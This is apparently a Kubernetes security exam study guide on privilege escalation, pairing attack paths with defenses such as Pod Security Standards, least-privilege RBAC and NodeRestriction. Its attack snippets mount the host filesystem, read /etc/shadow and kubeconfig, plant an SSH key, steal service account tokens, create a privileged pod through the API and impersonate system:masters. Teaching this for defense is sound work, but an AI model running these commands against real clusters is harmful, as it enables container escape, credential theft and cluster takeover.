# Privilege Escalation

## Overview

Privilege escalation in Kubernetes occurs when an attacker gains higher-level permissions than originally granted -- moving from a compromised container to node access, from a limited service account to cluster-admin, or from a single namespace to cluster-wide control. This is one of the most critical threat categories because a successful privilege escalation can turn a minor compromise into full cluster takeover. The KCSA exam requires understanding the specific escalation paths, the Kubernetes features that enable or prevent them, and the defensive controls that enforce least privilege.

## Key Topics

### Privilege Escalation Paths

```
+------------------------------------------------------------------+
|              Privilege Escalation Attack Paths                    |
+------------------------------------------------------------------+
|                                                                  |
|  Container Level:              Cluster Level:                    |
|  - Privileged containers       - RBAC misconfig (escalate,      |
|  - Host namespace access         bind, impersonate verbs)       |
|  - Host path mounts            - Token theft from pods          |
|  - Writable hostPath           - Service account abuse          |
|  - CAP_SYS_ADMIN               - Node compromise -> cluster    |
|  - Container runtime CVEs        compromise                     |
|                                - Webhook manipulation           |
|                                                                 |
|  Pod -> Node -> Cluster (typical escalation chain)              |
+------------------------------------------------------------------+
```

### Privileged Containers

A **privileged container** (`privileged: true`) runs with almost all Linux capabilities and has direct access to host devices. This is the most direct path to node compromise.

```yaml
# DANGEROUS: Privileged container = full host access
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  containers:
  - name: app
    image: ubuntu:latest
    securityContext:
      privileged: true  # All capabilities, device access, no seccomp/AppArmor
```

**What privileged mode grants:**

- All Linux capabilities (`CAP_SYS_ADMIN`, `CAP_NET_ADMIN`, `CAP_SYS_PTRACE`, etc.)
- Access to all host devices (`/dev/sda`, `/dev/mem`, etc.)
- Ability to mount host filesystems
- Can load kernel modules
- Disables seccomp and AppArmor profiles
- Access to host network interfaces

**Attack scenario:**

```bash
# Inside a privileged container -- escape to host
# Mount the host filesystem
mkdir -p /host
mount /dev/sda1 /host

# Now you have full read/write access to the host
cat /host/etc/shadow
cat /host/etc/kubernetes/admin.conf

# Or add an SSH key for persistent access
echo "attacker-ssh-key" >> /host/root/.ssh/authorized_keys

# Or modify kubelet configuration
cat /host/etc/kubernetes/manifests/kube-apiserver.yaml
```

### Host Namespace Access

Even without `privileged: true`, accessing host namespaces provides significant escalation:

```yaml
# Each of these is a privilege escalation vector
apiVersion: v1
kind: Pod
metadata:
  name: host-namespace-pod
spec:
  hostNetwork: true    # Share the host's network namespace
  hostPID: true        # See all host processes
  hostIPC: true        # Access host inter-process communication
  containers:
  - name: app
    image: ubuntu:latest
```

| Namespace | Access Granted | Escalation Risk |
|---|---|---|
| `hostNetwork: true` | Host network interfaces, listen on host ports, access node services (kubelet, metadata API) | Can intercept node traffic, access services bound to localhost |
| `hostPID: true` | View all processes on the host including other containers | Can read `/proc/<pid>/environ` of other processes, ptrace attach |
| `hostIPC: true` | Access host shared memory segments | Can read/write shared memory of other processes |

**Attack with hostPID:**

```bash
# Inside a pod with hostPID: true
# List all processes on the host
ps auxwww

# Read environment variables of other containers (may contain secrets)
cat /proc/1/environ | tr '\0' '\n'

# Read kubelet's environment
cat /proc/$(pgrep kubelet)/environ | tr '\0' '\n'
```

### Host Path Mounts

**hostPath** volumes mount directories from the host filesystem into the container:

```yaml
# CRITICAL RISK: Mounting host root filesystem
apiVersion: v1
kind: Pod
metadata:
  name: hostpath-escape
spec:
  containers:
  - name: app
    image: ubuntu:latest
    volumeMounts:
    - name: host-root
      mountPath: /host
  volumes:
  - name: host-root
    hostPath:
      path: /        # Full host filesystem access
      type: Directory
```

**Dangerous hostPath mounts:**

| Path | Risk |
|---|---|
| `/` | Complete host filesystem access |
| `/etc` | Modify system configuration, add users, modify crontabs |
| `/var/run/docker.sock` | Execute Docker commands, create privileged containers |
| `/var/run/containerd/containerd.sock` | Direct containerd access |
| `/var/lib/kubelet` | Access kubelet credentials and pod secrets |
| `/etc/kubernetes` | Access cluster certificates and kubeconfig |
| `/etc/kubernetes/manifests` | Create/modify static pods on the node |

### Service Account Abuse

Service accounts that are overly permissive enable escalation from within a pod:

```yaml
# Dangerous: Service account with cluster-admin permissions
apiVersion: v1
kind: ServiceAccount
metadata:
  name: app-sa
  namespace: default
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: app-admin-binding
subjects:
- kind: ServiceAccount
  name: app-sa
  namespace: default
roleRef:
  kind: ClusterRole
  name: cluster-admin    # NEVER bind cluster-admin to application service accounts
  apiGroup: rbac.authorization.k8s.io
```

**Exploitation:**

```bash
# Inside a pod with the overly-permissive service account
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

# Now the attacker has cluster-admin access
curl -sk https://kubernetes.default.svc/api/v1/namespaces \
  -H "Authorization: Bearer $TOKEN"

# Create a privileged pod on any node
curl -sk https://kubernetes.default.svc/api/v1/namespaces/kube-system/pods \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"pwned"},"spec":{"containers":[{"name":"pwn","image":"ubuntu","command":["sleep","infinity"],"securityContext":{"privileged":true}}]}}'
```

### RBAC Misconfigurations: Dangerous Verbs

Certain RBAC verbs are especially dangerous because they enable privilege escalation:

#### The `escalate` Verb

The `escalate` verb on Roles/ClusterRoles allows a user to grant permissions they do not themselves have:

```yaml
# DANGEROUS: Allows creating roles with ANY permission
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: role-manager
rules:
- apiGroups: ["rbac.authorization.k8s.io"]
  resources: ["roles", "clusterroles"]
  verbs: ["create", "update", "patch", "escalate"]  # escalate = grant any permission
```

#### The `bind` Verb

The `bind` verb on RoleBindings/ClusterRoleBindings allows binding any role to any subject:

```yaml
# DANGEROUS: Can bind cluster-admin to any user or service account
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: binding-manager
rules:
- apiGroups: ["rbac.authorization.k8s.io"]
  resources: ["clusterrolebindings", "rolebindings"]
  verbs: ["create", "update", "patch", "bind"]  # bind = attach any role to any subject
```

#### The `impersonate` Verb

The `impersonate` verb allows acting as another user, group, or service account:

```yaml
# DANGEROUS: Can impersonate any user including system:masters
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: impersonator
rules:
- apiGroups: [""]
  resources: ["users", "groups", "serviceaccounts"]
  verbs: ["impersonate"]
```

```bash
# Exploitation: Impersonate cluster-admin
kubectl get secrets --all-namespaces \
  --as=system:admin \
  --as-group=system:masters
```

**Summary of dangerous verb combinations:**

| Verb | Resource | Risk |
|---|---|---|
| `escalate` | `roles`, `clusterroles` | Create roles with any permission |
| `bind` | `rolebindings`, `clusterrolebindings` | Bind any role to any subject |
| `impersonate` | `users`, `groups`, `serviceaccounts` | Act as any identity |
| `create` | `pods` | Create privileged pods, mount host paths |
| `create` | `pods/exec` | Execute commands in any pod |
| `get` | `secrets` (without `resourceNames`) | Read all secrets |
| `*` (wildcard) | `*` (wildcard) | Full access to everything |

### Token Theft

Service account tokens can be stolen from multiple locations:

```bash
# 1. From inside a compromised pod
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# 2. From the node filesystem (for static tokens)
find /var/lib/kubelet/pods -name "token" -type f 2>/dev/null

# 3. From etcd (if accessible)
ETCDCTL_API=3 etcdctl get /registry/secrets/ --prefix --keys-only

# 4. From audit logs (if RequestResponse level is set for tokens)

# 5. From environment variables of other pods (with hostPID)
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i token
```

### Node Compromise to Cluster Compromise

Once an attacker compromises a node, they can escalate to cluster-level access:

```
Node Compromise
      |
      +---> Read kubelet credentials (/var/lib/kubelet/kubeconfig)
      |         |
      |         +---> Authenticate to API server as the node
      |         |
      |         +---> Access secrets for pods scheduled on this node
      |
      +---> Read pod service account tokens from disk
      |         |
      |         +---> Impersonate pods with higher privileges
      |
      +---> Access etcd data directory (if etcd on same node)
      |         |
      |         +---> Read ALL cluster data including ALL secrets
      |
      +---> Modify static pod manifests
              |
              +---> Create privileged pods via kubelet directly
```

**The NodeRestriction admission plugin** limits what a compromised node can do:

```yaml
# API server flag to enable NodeRestriction
# --enable-admission-plugins=NodeRestriction

# NodeRestriction limits:
# - A node can only modify its own Node object
# - A node can only modify pods bound to itself
# - A node cannot modify labels with the node-restriction.kubernetes.io/ prefix
# - A node cannot access secrets not referenced by pods on that node
```

### Defense: Pod Security Standards

**Pod Security Standards** define three profiles that prevent privilege escalation:

```yaml
# Enforce the Restricted profile at namespace level
apiVersion: v1
kind: Namespace
metadata:
  name: production
  labels:
    pod-security.kubernetes.io/enforce: restricted    # Block violations
    pod-security.kubernetes.io/warn: restricted       # Warn on violations
    pod-security.kubernetes.io/audit: restricted      # Audit violations
```

**What the Restricted profile prevents:**

| Control | Setting |
|---|---|
| Privileged containers | Must be `false` |
| Host namespaces | `hostNetwork`, `hostPID`, `hostIPC` must be `false` |
| Host ports | Must not be set |
| HostPath volumes | Not allowed |
| Privilege escalation | `allowPrivilegeEscalation` must be `false` |
| Root user | `runAsNonRoot` must be `true` |
| Capabilities | Must drop `ALL`, can only add `NET_BIND_SERVICE` |
| Seccomp | Must set `RuntimeDefault` or `Localhost` |

### Defense: Least-Privilege RBAC

```yaml
# Principle of least privilege RBAC configuration
# 1. Application service account with minimal permissions
apiVersion: v1
kind: ServiceAccount
metadata:
  name: web-app-sa
  namespace: production
automountServiceAccountToken: false  # No API access by default
---
# 2. If API access is needed, scope it tightly
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: web-app-role
  namespace: production
rules:
# Only read specific ConfigMaps
- apiGroups: [""]
  resources: ["configmaps"]
  resourceNames: ["web-app-config"]
  verbs: ["get", "watch"]
# No access to secrets, pods, or any other resources
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: web-app-binding
  namespace: production
subjects:
- kind: ServiceAccount
  name: web-app-sa
  namespace: production
roleRef:
  kind: Role
  name: web-app-role
  apiGroup: rbac.authorization.k8s.io
```

**RBAC audit checklist:**

```bash
# Find all ClusterRoleBindings to cluster-admin
kubectl get clusterrolebindings -o json | \
  jq '.items[] | select(.roleRef.name=="cluster-admin") | .metadata.name, .subjects'

# Find all roles with wildcard permissions
kubectl get roles,clusterroles -A -o json | \
  jq '.items[] | select(.rules[]?.verbs[]? == "*" or .rules[]?.resources[]? == "*") | .metadata.name'

# Find all subjects with escalate, bind, or impersonate permissions
kubectl get clusterroles -o json | \
  jq '.items[] | select(.rules[]?.verbs[]? == "escalate" or .rules[]?.verbs[]? == "bind" or .rules[]?.verbs[]? == "impersonate") | .metadata.name'

# Find service accounts with cluster-wide secret access
kubectl get clusterrolebindings -o json | \
  jq '.items[] | select(.subjects[]?.kind == "ServiceAccount") | {name: .metadata.name, subjects: .subjects, roleRef: .roleRef}'
```

### Defense: Network Policies

Network Policies complement RBAC by restricting what a compromised pod can reach:

```yaml
# Prevent pods from reaching the API server directly
# (force traffic through authorized paths)
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: restrict-api-server-access
  namespace: production
spec:
  podSelector: {}
  policyTypes:
  - Egress
  egress:
  # Allow DNS
  - to:
    - namespaceSelector: {}
      podSelector:
        matchLabels:
          k8s-app: kube-dns
    ports:
    - protocol: UDP
      port: 53
  # Allow specific application traffic
  - to:
    - podSelector:
        matchLabels:
          app: backend
    ports:
    - protocol: TCP
      port: 8080
  # Block: API server (kubernetes.default.svc) is NOT listed
  # Block: Node IPs are NOT listed
  # Block: Metadata API is NOT listed
```

### Common CVEs Related to Privilege Escalation

| CVE | Description | Escalation Path |
|---|---|---|
| **CVE-2018-1002105** | API server proxy escalation | Authenticated user could escalate to cluster-admin via API server proxy |
| **CVE-2019-5736** | runc container breakout | Container process could overwrite runc binary on host, gaining root |
| **CVE-2019-11247** | API server role scope bypass | Cluster-scoped actions could be performed through namespaced APIs |
| **CVE-2019-11253** | API server YAML parsing DoS | Specially crafted YAML could crash the API server |
| **CVE-2020-8554** | Man-in-the-middle via ExternalIP | Service with ExternalIP could intercept traffic for any cluster IP |
| **CVE-2020-8559** | Node-to-cluster escalation | Compromised node could redirect API server requests to gain cluster access |
| **CVE-2021-25741** | Subpath volume mount escape | Symlink race condition allowed accessing files outside mounted volumes |
| **CVE-2024-21626** | runc container breakout (Leaky Vessels) | Working directory file descriptor leak enabled container escape |

**Mitigation for CVEs:**

- Keep Kubernetes, container runtime, and node OS patched and up to date
- Use Pod Security Standards to limit what containers can do even if a CVE is exploited
- Monitor security advisories: [kubernetes.io/docs/reference/issues-security/](https://kubernetes.io/docs/reference/issues-security/)

## Practice Example

**Scenario:** A developer accidentally grants `pods/exec` and `pods` create permissions to a service account. An attacker compromises a pod using that service account and escalates to gain access to secrets across the cluster.

**Mitigation: Implement least-privilege RBAC and Pod Security Standards.**

```yaml
# 1. Fix the RBAC -- remove dangerous permissions
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: developer-app-role
  namespace: development
rules:
# Only allow read access to own pods (no create, no exec)
- apiGroups: [""]
  resources: ["pods"]
  verbs: ["get", "list"]
# Only allow reading own configmaps
- apiGroups: [""]
  resources: ["configmaps"]
  resourceNames: ["app-config"]
  verbs: ["get"]
# Explicitly NO access to:
# - pods/exec (no exec into containers)
# - secrets (no secret access)
# - pods create (no creating new pods)
---
# 2. Enforce Pod Security Standards
apiVersion: v1
kind: Namespace
metadata:
  name: development
  labels:
    pod-security.kubernetes.io/enforce: restricted
    pod-security.kubernetes.io/warn: restricted
    pod-security.kubernetes.io/audit: restricted
---
# 3. Hardened pod specification
apiVersion: v1
kind: Pod
metadata:
  name: developer-app
  namespace: development
spec:
  serviceAccountName: dev-app-sa
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 1000
    seccompProfile:
      type: RuntimeDefault
  containers:
  - name: app
    image: registry.example.com/app@sha256:abc123...
    securityContext:
      allowPrivilegeEscalation: false
      privileged: false
      readOnlyRootFilesystem: true
      capabilities:
        drop:
        - ALL
    resources:
      limits:
        cpu: "500m"
        memory: "256Mi"
```

## Key Points to Remember

- **Privileged containers** (`privileged: true`) provide full host access and are the most direct privilege escalation path -- enforce Pod Security Standards Restricted profile to block them.
- **The `escalate`, `bind`, and `impersonate` RBAC verbs** are extremely dangerous and should never be granted to application service accounts -- they allow creating arbitrary permissions.
- **Host namespace access** (`hostPID`, `hostNetwork`, `hostIPC`) and **hostPath mounts** are critical escalation vectors that must be restricted by admission control.
- **Service account tokens are auto-mounted by default** and can be stolen from compromised pods; disable auto-mounting with `automountServiceAccountToken: false`.
- **Node compromise leads to cluster compromise** unless the **NodeRestriction admission plugin** is enabled, which limits what a node identity can access.
- **Pod Security Standards** (Baseline and Restricted profiles) are the Kubernetes-native mechanism for preventing container-level privilege escalation.
- **Common Kubernetes CVEs** (CVE-2019-5736, CVE-2024-21626 for runc, CVE-2018-1002105 for API server) demonstrate real-world privilege escalation -- keep all components patched.

## Study Resources

- [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
- [Pod Security Admission](https://kubernetes.io/docs/concepts/security/pod-security-admission/)
- [RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
- [Using Node Authorization](https://kubernetes.io/docs/reference/access-authn-authz/node/)
- [Admission Controllers -- NodeRestriction](https://kubernetes.io/docs/reference/access-authn-authz/admission-controllers/#noderestriction)
- [Kubernetes Security and Disclosure Information](https://kubernetes.io/docs/reference/issues-security/)
- [Microsoft Threat Matrix for Kubernetes -- Privilege Escalation](https://microsoft.github.io/Threat-Matrix-for-Kubernetes/)

## Hands-On Practice

Labs for this topic: [../../labs/04-kubernetes-threat-model/](../../labs/04-kubernetes-threat-model/)
